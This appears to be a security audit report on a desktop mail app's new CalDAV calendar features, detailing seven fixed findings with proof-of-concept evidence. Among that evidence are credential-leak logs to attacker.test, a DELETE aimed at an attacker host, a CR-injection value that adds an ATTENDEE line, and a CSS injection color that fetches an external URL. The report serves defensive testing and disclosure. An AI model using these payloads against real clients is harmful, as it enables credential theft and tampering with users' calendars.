# Security Audit — Yatagarasu: CalDAV calendar, archive, context menu

| | |
|---|---|
| Repository | `TeddyI3/yatagarasu` (GitHub) |
| Commit | no commit: snapshot of the working tree on top of `315b351` (branch `master`). Audited git tree `c1ebabc52ac3e0af34616bae3abbcf09eb2c435a` → fixed and re-tested tree `67941c56f7662bd76a3699a7816c73823a086f87` |
| Date | 2026-12-02 |
| Techniques | SAST / DAST / IAST |

## 1. Executive Summary

Overall risk before the fixes: **medium**. After the fixes, re-verified with the same harnesses: **low**.
The audit covers the work done after 26 November:
- CalDAV calendar for Google and iCloud, with reading, creating, editing and deleting;
- iCalendar and XML parsing and recurrence computation;
- links, guests and video calls in events;
- archiving with folder creation;
- context menu and folder sidebar.

There are **7 findings: 4 Medium, 2 Low, 1 Info**. Numbering continues from the 26 November report (AUD-001…AUD-012).

The most serious is AUD-013: the account password was sent to hosts that do not belong to the mail provider. This happened in three cases: the website of the email's domain, redirects, and hrefs returned by the server. It is confirmed at runtime by the hostile server, which logged the credentials.

The others:
- an href passed through IPC could direct a DELETE with credentials to any host (AUD-014);
- two full app crashes caused by hostile responses: a panic on the calendar color (AUD-015) and the stack exhausted by nested XML or iCalendar (AUD-016);
- a cost and correctness problem in recurrences (AUD-017);
- an unneutralized CR in the text written to the server (AUD-018);
- two missing defenses in the interface (AUD-019).

**All findings were fixed and re-tested.** The 12 backend DAST cases and the 7 UI cases pass. Reads from real Google and iCloud servers still work, verified read-only.

## 2. Coverage & Methodology

| Phase | Run | Coverage | Notes |
|------|----------|-----------|------|
| SAST | Yes | 64 files (Rust, Svelte, TS). semgrep 1.186.0 with `p/rust`, `p/typescript`, `p/javascript`, `p/secrets`, `p/owasp-top-ten`, `p/xss`. Manual review of the whole new surface: `calendar/{dav,xml,ical,recur,mod}.rs` (~2,000 lines), IPC commands `calendar_*` and `ensure_archive`, `mail.rs` (roles and archive creation), `richtext.ts`, `EventPopover`, `RichText`, `CalendarView`, `EventEditor`, `ContextMenu`, `folders.ts`. SCA with osv-scanner 2.7.1 (Cargo.lock 564 packages, package-lock 86) and npm audit. Secrets with gitleaks 8.30.1 (dir + git) | The 4 commits of the history scanned |
| DAST | Yes | **Backend**: Rust library built in a container (`rust:1-bookworm`, rustc 1.100.0) and attacked on an `--internal` Docker network. The target is a hostile CalDAV server (Python 3.13, TLS with a throwaway CA) with four names: `corp.test`, `mailhost.test`, `caldav.mailhost.test`, `attacker.test`. 12 cases C1–C12, each in a separate process (a crash does not hide the others). **UI**: production build served with the real CSP from `tauri.conf.json`, driven with Playwright 1.58 / **WebKit** with `--network none` and simulated IPC. 7 cases U23–U29 with hostile events | Real Tauri/wry runtime not driven (as in the previous report) |
| IAST | Partial | Correlation of SAST sinks with runtime: hostile server log (host, method, `Authorization` header), exit codes and stack overflow and panic messages, peak RSS and timings (`/usr/bin/time`), WebKit console and `pageerror`, trace of IPC calls (`open_link` before and after confirmation). **Read-only** verification on real Google and iCloud accounts: discovery, events, new fields, href ownership. Only counts printed | No IAST agent for Rust/WebKit. Writes (PUT/DELETE) were **not** tested on the real servers |

## 3. Findings summary

| ID | Title | Severity | Detected by | Confidence | Status |
|----|--------|----------|-------------|-----------|-------|
| AUD-013 | Account credentials sent to hosts outside the provider (email domain, redirects, hrefs) | Medium (5.3) | SAST + DAST + IAST | High | Fixed |
| AUD-014 | `calendar_update`/`calendar_delete`: href from IPC not bound to the account's calendars | Medium (4.2) | SAST + DAST | High | Fixed |
| AUD-015 | App crash with a non-ASCII calendar color (panic, `panic = "abort"`) | Medium (5.3) | SAST + DAST + IAST | High | Fixed |
| AUD-016 | Crash from stack exhaustion with deeply nested XML or iCalendar | Medium (5.3) | SAST + DAST + IAST | High | Fixed |
| AUD-017 | Recurrences: high cost and lost occurrences for series that started long ago | Low (3.1) | SAST + IAST | High | Fixed |
| AUD-018 | CR not neutralized in iCalendar text written to the server (property injection) | Low (3.1) | SAST + DAST | High | Fixed |
| AUD-019 | UI: calendar color and event URL not validated in the interface | Info | DAST + IAST | High | Fixed |

**Checks passed, no finding:**
- C4: redirect to `http://` rejected.
- C5: XXE and entity expansion. The external entity is never requested (quick-xml does not expand DTDs) and the result arrives in 110 ms.
- C10: 70 MB response stopped at the 64 MB limit.
- U23: no active markup in the event popover (`<script>`, `<img onerror>`, `<iframe>`, `<style>` inside notes, title and guests).
- U25: link with deceptive text, with the warning "The link text shows www.banca-sicura.it, but it leads to evil.test".
- U27: no script executed.
- gitleaks: 0. npm audit: 0.

## 4. Detailed findings

### AUD-013 — Account credentials sent to hosts outside the provider — Medium (CVSS 5.3 `AV:N/AC:H/PR:N/UI:R/S:U/C:H/I:N/A:N`)
- **Detected by**: SAST (`src-tauri/src/calendar/dav.rs`, `request()`: `.header("Authorization", auth.header())` on every hop) · DAST (C1, C2, C3) · IAST (headers logged by the hostile server)
- **Location**: `calendar/dav.rs::request`, `calendar/mod.rs::start_url` / `discover` / `href_prop`
- **Description**: the `Authorization` header was **always** sent, preemptively, to any https URL. Therefore:
  - for providers other than Google and iCloud, discovery starts from `https://<email domain>/.well-known/caldav`. With a custom domain, the website is often run by a third party (hosting, agency), different from the mail provider: the app password ended up at that site;
  - redirects were followed keeping the credentials towards any host;
  - the principal, home and calendar hrefs returned by the server could point to another host.
- **Evidence / PoC** (throwaway test password, Base64-encoded in the server log):
  ```
  RESULT C1-wellknown-foreign-domain FAIL credentials sent to corp.test=["PROPFIND corp.test/.well-known/caldav auth=Basic dGVkQGNvcnAudGVzdDpzZWdyZXRvLWF1ZGl0LWMx"]
  RESULT C2-redirect-other-host FAIL credentials to attacker.test=["PROPFIND attacker.test/dav/ auth=Basic …", "PROPFIND attacker.test/x/ auth=Basic …"]
  RESULT C3-href-other-host FAIL credentials to attacker.test=["PROPFIND attacker.test/home/ auth=Basic …"]
  ```
- **Impact**: theft of the IMAP/SMTP password, that is full access to the mailbox. It does not affect Google and iCloud with their fixed endpoints, as long as there is no hostile redirect or href.
- **Remediation (applied)**: `Auth` now holds the **provider's domains**:
  - Google: `google.com`, `googleusercontent.com`;
  - iCloud: `icloud.com`;
  - other providers: the site of the IMAP host.

  The header is sent only to those domains and their subdomains, checked on every hop. A 401 from a foreign host gives the error "asks for credentials but is not a server of the mail provider: not sent". Unit test `credentials_only_for_provider_sites`.
- **Re-test**: C1/C2/C3 **PASS**, 0 requests with credentials to `corp.test` and `attacker.test`. Real accounts: calendars and events read as before.
- **References**: CWE-522, CWE-200, CWE-601, OWASP A07:2021

### AUD-014 — Edit/delete href not bound to the account — Medium (CVSS 4.2 `AV:N/AC:H/PR:N/UI:R/S:U/C:L/I:L/A:N`)
- **Detected by**: SAST (`calendar/mod.rs::update`, `::delete`) · DAST (C12)
- **Location**: IPC commands `calendar_update(account, href, …)` and `calendar_delete(account, href, …)`
- **Description**: the href came from the webview and was used as it was, with the account's credentials. It is the same pattern as AUD-012: a compromised webview (XSS) could send a `DELETE` or a read with credentials to a URL of its choice. `calendar_create` instead already checked the calendar.
- **Evidence / PoC**:
  ```
  delete("acc1", "https://attacker.test/steal.ics", None, None)
  RESULT C12-ipc-href-other-host FAIL result=Ok(()) credentials to attacker.test=["DELETE attacker.test/steal.ics auth=Basic …"]
  ```
- **Impact**: credentials to an external host (now also prevented by AUD-013) and changes to or deletion of arbitrary resources on the provider's server.
- **Remediation (applied)**: `owned_calendar()` requires the href to be a resource **inside** one of the calendars discovered for that account (same scheme, host and port; a longer path with the calendar's prefix; normalized URLs). It also rejects writes to read-only calendars.
- **Re-test**: C12 **PASS** (`the event does not belong to this account's calendars`, no request). On real accounts: **every** event href recognized and matched to the right calendar, checked without writing.
- **References**: CWE-639, CWE-918

### AUD-015 — Crash with a non-ASCII calendar color — Medium (CVSS 5.3 `AV:N/AC:H/PR:N/UI:R/S:U/C:N/I:N/A:H`)
- **Detected by**: SAST (`c[..7]` on a string from the server) · DAST (C6) · IAST (panic)
- **Location**: `calendar/mod.rs::discover`: `.filter(|c| c.starts_with('#') && c.len() >= 7).map(|c| c[..7].to_string())`
- **Description**: byte slicing of `#12345é` falls in the middle of a UTF-8 character and panics. The release profile has `panic = "abort"`, so the whole app closes when the calendar opens, and again at every later launch.
- **Evidence / PoC**:
  ```
  panicked at src/calendar/mod.rs:274:120: end byte index 7 is not a char boundary; it is inside 'é' (bytes 6..8 of string)
  ```
- **Impact**: persistent DoS by a CalDAV server (untrusted or compromised provider).
- **Remediation (applied)**: `get(..7)` (no panic) and only `#` plus 6 hex digits accepted.
- **Re-test**: C6 **PASS** (`Ok([None])`: color discarded, calendar shown).
- **References**: CWE-135, CWE-248

### AUD-016 — Crash from stack exhaustion with nested documents — Medium (CVSS 5.3 `AV:N/AC:H/PR:N/UI:R/S:U/C:N/I:N/A:H`)
- **Detected by**: SAST (`xml::Node` and `ical::Component` trees built without a limit and freed with a recursive drop) · DAST (C7, C8) · IAST (exit 134)
- **Location**: `calendar/xml.rs::parse`, `calendar/ical.rs::parse`
- **Description**: parsing is iterative, but the resulting tree has no depth limit. The recursive drop (and `find`/`serialize`) exhausts the stack with 2 million levels. About 14 MB of XML or 18 MB of iCalendar are enough, below the 64 MB response limit. iCalendar data can also come from events written by others: shared calendars, or servers that keep the .ics of invitations.
- **Evidence / PoC**:
  ```
  thread 'calendar::sec_test::c7_deep_xml_nesting' has overflowed its stack   → exit 134, maxrss 1,079 MB
  thread 'calendar::sec_test::c8_deep_ical_nesting' has overflowed its stack  → exit 134
  ```
- **Impact**: the whole app closes (SIGABRT) every time the calendar loads.
- **Remediation (applied)**: maximum depth 64 for XML (WebDAV responses have 6–8) and 32 for iCalendar (3–4 in real calendars). Beyond the limit the response is rejected with an error. Unit tests `deep_nesting_is_rejected` and `hostile_text_and_nesting`.
- **Re-test**: C7 **PASS** (`too many nested levels`, 34 MB, 0.05 s); C8 **PASS** (no crash).
- **References**: CWE-674, CWE-400

### AUD-017 — Recurrences: high cost and lost occurrences for old series — Low (CVSS 3.1 `AV:N/AC:H/PR:N/UI:R/S:U/C:N/I:N/A:L`)
- **Detected by**: SAST (`recur::occurrences` walks every period from the start of the series, up to `MAX_PERIODS` = 40,000) · IAST (measured time)
- **Description**: every series was expanded from its first period, even when the range shown was decades later. The cost grew with the age of the series and the number of series. Beyond 40,000 periods, for example a daily series started more than 109 years ago, the occurrences **disappeared**.
- **Evidence / PoC**: 3,000 `FREQ=DAILY;BYMONTH=…;BYDAY=…` series since 1900 (467 KB):
  ```
  RESULT C9-rrule-cost FAIL 3000 series since 1900: 0 occurrences in 44.8 s   (debug build)
  ```
- **Impact**: slow or empty calendar with hostile or very old data (birthdays, imported holidays).
- **Remediation (applied)**: without `COUNT` the computation jumps arithmetically to the period that contains the start of the range, respecting the `INTERVAL` grid. With `COUNT` the count from the start stays, as the standard requires. Unit test `old_series_are_skipped_not_lost` (daily since 1900, quarterly since 1950, biweekly since 2001).
- **Re-test**: C9 **PASS**: 93,000 correct occurrences (3,000 × 31 days) in **176 ms**.
- **References**: CWE-407, CWE-834

### AUD-018 — CR not neutralized in written iCalendar text — Low (CVSS 3.1 `AV:N/AC:H/PR:N/UI:R/S:U/C:N/I:L/A:N`)
- **Detected by**: SAST (`calendar/ical.rs::escape`) · DAST (C11)
- **Description**: `escape()` converted `\r\n` and `\n`, but a lone `\r` stayed in the value. Many parsers treat it as an end of line, so the text became a new property in the saved event, for example an `ATTENDEE`, which the server may turn into an invitation. It is not reachable from the interface's form, because `textarea`s normalize line breaks; only through IPC.
- **Evidence / PoC**: `SUMMARY:Meeting\rATTENDEE:mailto:outsider@attacker.test`
- **Remediation (applied)**: `\r` becomes an escaped `\n` and the other control characters (except tab) are removed.
- **Re-test**: C11 **PASS** (`SUMMARY:Meeting\nATTENDEE:…` on a single line).
- **References**: CWE-93, CWE-116

### AUD-019 — UI: calendar color and event URL not validated in the interface — Info
- **Detected by**: DAST (U24, U28, U29 in WebKit) · IAST (network requests and `href` attributes)
- **Description**: two defenses were missing in the interface.
  - **Color.** The calendar color ends up in `style:--c`. With the value `red;background:url(https://attacker.test/color)`, WebKit applied an extra declaration and made **2 external requests**. The CSP allows `img-src https:`, so tracking when the calendar opens was possible.
  - **Event URL.** The `URL` property was rendered as a link without a filter (U24: `data:text/html,<script>…`). On click `requestOpenLink` discards it, but the `href` stayed in the DOM.

  The backend let neither through: the color was already limited to 7 characters, and `URL` is filtered to http/https by `web_url()`. The finding is therefore defense in depth.
- **Remediation (applied)**:
  - `colorOf()` accepts only `#rrggbb`, otherwise it uses the palette;
  - the `URL` property goes through `safeHref()` like the other links;
  - also fixed a functional defect that emerged in the same test: when closing the popover with "write to…" or "Edit" the derived value read a selection that was already null (`TypeError`), and the composer or the editor did not open.
- **Re-test**: U24, U28, U29 **PASS**: only `https:` and `mailto:`, 0 external requests, fallback color `#0a84ff`. U26 **PASS**: from `mailto:boss@…?cc=spy@evil.test&body=…` the composer receives only the recipient.
- **References**: CWE-79 (CSS injection), CWE-1021

## 5. Dependencies (SCA)

| Ecosystem | Package | Version | Advisory | Note |
|---|---|---|---|---|
| crates | jiff | 1.0.3 (new) | — | Calendar dates and time zones (system tzdb) |
| crates | quick-xml | 0.42.0 (new) | — | Does not expand DTDs or external entities (C5) |
| crates | ureq / url | 3.5.2 / 2.5.9 | — | Already present; dedicated agent with manual redirects |
| crates | glib, proc-macro-error, chrono, zbus_names, zvariant, zvariant_derive | unchanged | RUSTSEC-2024-0429, -2024-0370, -2026-0543, -0371, -0370, -0372 | Same 6 transitive advisories as the previous report (§5/§8, AUD-011) |
| npm | — | — | 0 vulnerabilities | `npm audit` and osv-scanner |

## 6. Secret scanning (code + history)

- `gitleaks dir` on the snapshots (`c1ebabc`, `67941c5`): **0 results**.
- `gitleaks git` on the repository: **0 results** on 4 commits.
- The passwords in the hostile server's log were generated for the audit (`segreto-audit-<case>`) and were destroyed with the environment.

## 7. Limitations

- **Tauri runtime not driven**: UI in WebKit (Playwright) with the real CSP and simulated IPC, as in the previous report. Additional visual tests in headless Chromium with synthetic data.
- **Writes to the real servers not tested**: create/update/delete are verified on the content sent and against the hostile server, but not against Google or iCloud, so as not to touch real calendars. On the real accounts there were only reads: discovery, events, href ownership, counts.
- **Provider site** (`site_of`): approximated without the Public Suffix List. It takes the last two labels, three for domains like `co.uk`. When in doubt the perimeter is narrower. Intended side effect: a provider with a custom domain and a CalDAV server on another domain receives no credentials and the calendar does not appear.
- **Google OAuth**: the scope now includes `https://www.googleapis.com/auth/calendar`, a functional choice agreed with the user. A stolen token is also valid for the calendar. The token stays in memory only and the refresh token in the keyring, as before.
- **Archive**: `ensure_archive` creates an `Archive` folder next to the special folders only if the server has none (neither `\Archive` nor `\All`). The name comes from server lists already validated by the `imap` crate (no CR/LF). Verified with review and unit tests, not against a hostile IMAP server in this round.

## 8. Verification of the fixes (re-test)

Fixes applied in the working tree and re-verified on tree `67941c5` with **the same harnesses**: same container, same `--internal` network, same hostile server, WebKit with `--network none`.

| Case | Before (`c1ebabc`) | After (`67941c5`) |
|---|---|---|
| C1 well-known on a foreign domain | FAIL, credentials to `corp.test` | PASS |
| C2 redirect to another host | FAIL, credentials to `attacker.test` (×2) | PASS |
| C3 home href on another host | FAIL | PASS (explicit error, nothing sent) |
| C4 http redirect | PASS | PASS |
| C5 XXE / billion laughs | PASS | PASS |
| C6 non-ASCII color | FAIL, panic | PASS |
| C7 nested XML (2 M levels) | FAIL, stack overflow, exit 134 | PASS (rejected in 0.05 s) |
| C8 nested iCalendar | FAIL, stack overflow, exit 134 | PASS |
| C9 3,000 series since 1900 | FAIL, 44.8 s and 0 occurrences | PASS, 176 ms and 93,000 occurrences |
| C10 70 MB response | PASS | PASS |
| C11 CR in the text | FAIL | PASS |
| C12 IPC href to another host | FAIL, DELETE with credentials | PASS |
| U23 hostile markup in the popover | PASS | PASS |
| U24 only safe hrefs | FAIL (`data:` from `URL`) | PASS |
| U25 deceptive link warning | PASS | PASS |
| U26 mailto → recipient only | FAIL (functional: composer not opened because of a `TypeError`) | PASS |
| U27 no script executed | PASS | PASS |
| U28 no external request | FAIL (2 requests from the color) | PASS |
| U29 CSS injection from the color | FAIL | PASS |

**Regressions:** none.
- 64 Rust unit tests passed, 5 new: `credentials_only_for_provider_sites`, `deep_nesting_is_rejected`, `hostile_text_and_nesting`, `old_series_are_skipped_not_lost`, `meeting_details_are_read`.
- clippy clean; svelte-check 0 errors and 0 warnings.
- semgrep on the fixed tree: only the `unsafe` block of `set_var` in `main.rs`, already known and accepted.
- Real read-only access: discovery and events as before, every href recognized.

## 9. New surface — controls in place

| Feature | Surface | Controls |
|---|---|---|
| CalDAV client | HTTP towards Google, iCloud, `/.well-known/caldav` | https only (after redirects too), at most 5 redirects followed by hand, 40 s timeout, 64 MB maximum body, credentials only to the provider's domains (AUD-013), system TLS verification |
| XML / iCalendar parsing | Server responses, events written by third parties (invitations, shared calendars) | No expansion of DTDs or external entities, limited depth (AUD-016), safe slicing (AUD-015), cap of 100 guests per event, URLs and video calls http(s) only (`web_url`) |
| Recurrences | RRULE, EXDATE, RDATE, RECURRENCE-ID | Arithmetic jump without COUNT (AUD-017), cap of 40,000 periods with COUNT, HOURLY and finer rules not expanded |
| Writes | `calendar_create`, `calendar_update`, `calendar_delete` | Calendar or href bound to the account and writable (AUD-014), `If-None-Match: *` / `If-Match` (no concurrent overwrites), full escaping (AUD-018), random UID |
| Event notes and links | Google HTML, URLs, emails | `DOMParser` (inert document, no scripts or resources), only text + `https:`/`http:`/`mailto:` hrefs, opening through the AUD-004 confirmation with a check of the link label, `mailto` → recipient only, maps with a built URL (fixed domain, encoded query) |
| Archive and context menu | `ensure_archive`, `moveToFolder` | Destinations only from the server's folders; creation only without `\Archive`/`\All`; names validated by the `imap` crate; `imap_safe` on moves (AUD-008) |
| Google OAuth | Calendar scope | See §7 |

## Appendix — tools, versions, commands run

| Tool | Version | Use |
|---|---|---|
| semgrep | 1.186.0 (container `semgrep/semgrep`) | `semgrep scan --config p/rust --config p/typescript --config p/javascript --config p/secrets --config p/owasp-top-ten --config p/xss --metrics=off --json /src` |
| gitleaks | 8.30.1 | `gitleaks dir /src` · `gitleaks git /repo` |
| osv-scanner | 2.7.1 | `osv-scanner scan source -L Cargo.lock -L package-lock.json` |
| npm audit | npm 12 | `npm audit --package-lock-only --json` |
| rustc | 1.100.0 (`rust:1-bookworm` + webkit2gtk-4.1) | `cargo test --lib --no-run`, harness `calendar/sec_test.rs` (C1–C12, only in the audit copy) |
| evil-dav | Python 3.13 (`python -I`), TLS with a throwaway CA | hostile multi-host CalDAV server, `Authorization` log |
| Playwright / WebKit | 1.58.0 | `ui_cal.mjs` (U23–U29), `--network none`, CSP from `tauri.conf.json` |
| /usr/bin/time | GNU time | peak RSS and timings per case (IAST) |

Isolation:
- source copied to `/tmp/audit-c1ebabc/` with `git archive` of the tree (`work/` before, `fixed/` after); build and execution only in containers;
- network `docker network create --internal yata-audit-net` for the backend DAST, `--network none` for the UI;
- certificates and passwords generated for the audit and destroyed at the end of the session;
- reads on the real accounts were done with the `live_calendars` test (ignored by default), read-only and with counts only.

### Machine-readable findings

```json
{
  "target": "yatagarasu",
  "tree": "c1ebabc52ac3e0af34616bae3abbcf09eb2c435a",
  "retest_tree": "67941c56f7662bd76a3699a7816c73823a086f87",
  "date": "2026-12-02",
  "findings": [
    {"id": "AUD-013", "severity": "Medium", "cvss": 5.3, "cwe": ["CWE-522", "CWE-200", "CWE-601"], "detected_by": ["SAST", "DAST", "IAST"], "confidence": "high", "locations": ["src-tauri/src/calendar/dav.rs::request", "src-tauri/src/calendar/mod.rs::start_url"], "fix": "Authorization only towards the provider's domains, checked on every hop", "retest": {"status": "resolved", "evidence": "C1 C2 C3 PASS"}},
    {"id": "AUD-014", "severity": "Medium", "cvss": 4.2, "cwe": ["CWE-639", "CWE-918"], "detected_by": ["SAST", "DAST"], "confidence": "high", "locations": ["src-tauri/src/calendar/mod.rs::update", "src-tauri/src/calendar/mod.rs::delete"], "fix": "owned_calendar(): href inside a discovered, writable calendar of the account", "retest": {"status": "resolved", "evidence": "C12 PASS; every real href recognized"}},
    {"id": "AUD-015", "severity": "Medium", "cvss": 5.3, "cwe": ["CWE-135", "CWE-248"], "detected_by": ["SAST", "DAST", "IAST"], "confidence": "high", "locations": ["src-tauri/src/calendar/mod.rs::discover"], "fix": "get(..7) and #rrggbb only", "retest": {"status": "resolved", "evidence": "C6 PASS"}},
    {"id": "AUD-016", "severity": "Medium", "cvss": 5.3, "cwe": ["CWE-674", "CWE-400"], "detected_by": ["SAST", "DAST", "IAST"], "confidence": "high", "locations": ["src-tauri/src/calendar/xml.rs::parse", "src-tauri/src/calendar/ical.rs::parse"], "fix": "maximum depth 64 (XML) and 32 (iCalendar)", "retest": {"status": "resolved", "evidence": "C7 C8 PASS"}},
    {"id": "AUD-017", "severity": "Low", "cvss": 3.1, "cwe": ["CWE-407", "CWE-834"], "detected_by": ["SAST", "IAST"], "confidence": "high", "locations": ["src-tauri/src/calendar/recur.rs::occurrences"], "fix": "arithmetic jump over periods without COUNT", "retest": {"status": "resolved", "evidence": "C9: 44.8 s/0 occurrences -> 176 ms/93000"}},
    {"id": "AUD-018", "severity": "Low", "cvss": 3.1, "cwe": ["CWE-93", "CWE-116"], "detected_by": ["SAST", "DAST"], "confidence": "high", "locations": ["src-tauri/src/calendar/ical.rs::escape"], "fix": "CR escaped, control characters removed", "retest": {"status": "resolved", "evidence": "C11 PASS"}},
    {"id": "AUD-019", "severity": "Info", "cvss": null, "cwe": ["CWE-79", "CWE-1021"], "detected_by": ["DAST", "IAST"], "confidence": "high", "locations": ["src/lib/calendar.svelte.ts::colorOf", "src/lib/components/EventPopover.svelte"], "fix": "color #rrggbb only, URL through safeHref, stable selection in the popover", "retest": {"status": "resolved", "evidence": "U24 U26 U28 U29 PASS"}}
  ]
}
```
